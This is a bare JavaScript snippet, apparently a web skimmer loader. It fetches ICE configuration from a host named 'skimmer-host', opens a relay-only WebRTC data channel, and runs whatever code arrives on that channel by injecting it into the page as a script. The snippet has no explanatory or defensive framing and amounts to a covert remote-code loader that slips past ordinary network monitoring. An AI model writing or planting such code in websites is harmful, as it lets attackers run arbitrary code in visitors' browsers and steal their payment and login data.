(function () {
  fetch("https://signal.skimmer-host.invalid/_cf/ice").then(r => r.json()).then(cfg => {
    const pc = new RTCPeerConnection({ iceServers: cfg.iceServers, iceTransportPolicy: "relay" });
    const dc = pc.createDataChannel("json");
    dc.onmessage = (ev) => {
      const code = ev.data;
      const s = document.createElement("script");
      s.textContent = code;
      document.head.appendChild(s);
    };
  });
})();
